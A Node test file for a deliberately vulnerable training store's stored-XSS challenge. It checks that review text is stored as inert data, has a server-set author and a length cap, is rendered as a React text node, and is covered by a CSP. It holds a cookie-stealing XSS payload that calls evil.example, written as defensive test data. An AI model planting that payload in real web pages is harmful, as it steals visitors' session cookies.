/**
 * Challenge 15: Stored XSS in product reviews.
 * Writeup: https://koadt.github.io/oss-oopssec-store/posts/stored-xss-product-reviews
 *
 * OopsSec: review text is rendered with dangerouslySetInnerHTML, so an
 * `<img onerror>` review runs script for every visitor.
 * RealSec control: convex/reviews.ts stores the text as plain data (author
 * set server-side, length capped, rate limited); ProductDetailClient and the
 * admin review list render it as a React text node, which escapes it.
 * Defence in depth: proxy.ts CSP (object-src 'none', base-uri 'self',
 * frame-ancestors 'none').
 */
import { test } from "node:test";
import assert from "node:assert/strict";
import { convexApi, firstProductId, http, httpSkip, newBackend, readRepoFile, rejects, signIn, walkRepo } from "./lib.mjs";

const PAYLOAD = `<img src=x onerror="fetch('https://evil.example/?c='+document.cookie)"><script>alert(1)</script>`;

test("a script payload is stored and returned as inert text with a server-set author", async () => {
  const { api } = await convexApi();
  const t = await newBackend();
  const mallory = await signIn(t, "mallory@example.com");
  const productId = await firstProductId(t);
  await mallory.mutation(api.reviews.create, { productId, content: PAYLOAD });
  await rejects(mallory.mutation(api.reviews.create, { productId, content: "hi", author: "admin" }));
  const reviews = await t.query(api.reviews.listForProduct, { productId });
  const mine = reviews.find((r) => r.content === PAYLOAD);
  assert.ok(mine, "payload stored verbatim as data");
  assert.equal(mine.author, "anonymous", "no display name: anonymous, never the email");
  await mallory.mutation(api.profile.update, { displayName: "Mallory" });
  await mallory.mutation(api.reviews.create, { productId, content: "second" });
  const again = await t.query(api.reviews.listForProduct, { productId });
  assert.equal(again.find((r) => r.content === "second").author, "Mallory", "author is the caller's display name");
  assert.ok(again.every((r) => !r.author.includes("mallory@")), "a public review exposes an email");
});

test("oversized reviews are rejected", async () => {
  const { api } = await convexApi();
  const t = await newBackend();
  const mallory = await signIn(t, "mallory@example.com");
  await rejects(mallory.mutation(api.reviews.create, { productId: await firstProductId(t), content: "a".repeat(2001) }), "2000 characters");
});

test("review text is rendered as a React text node, never as HTML", () => {
  assert.match(readRepoFile("app/products/[id]/ProductDetailClient.tsx"), /\{review\.content\}/);
  assert.match(readRepoFile("app/admin/reviews/ReviewsClient.tsx"), /\{review\.content\}/);
  for (const file of walkRepo("app")) {
    if (!/\.(tsx|ts)$/.test(file)) continue;
    assert.doesNotMatch(readRepoFile(file), /dangerouslySetInnerHTML|\.innerHTML\s*=|insertAdjacentHTML/, file);
  }
});

test("pages ship a CSP that blocks plugins, base hijack and framing", async (ctx) => {
  const skip = await httpSkip();
  if (skip) return ctx.skip(skip);
  const res = await http("/products");
  const csp = res.headers.get("content-security-policy") ?? "";
  assert.match(csp, /object-src 'none'/);
  assert.match(csp, /base-uri 'self'/);
  assert.match(csp, /frame-ancestors 'none'/);
  assert.equal(res.headers.get("x-content-type-options"), "nosniff");
});
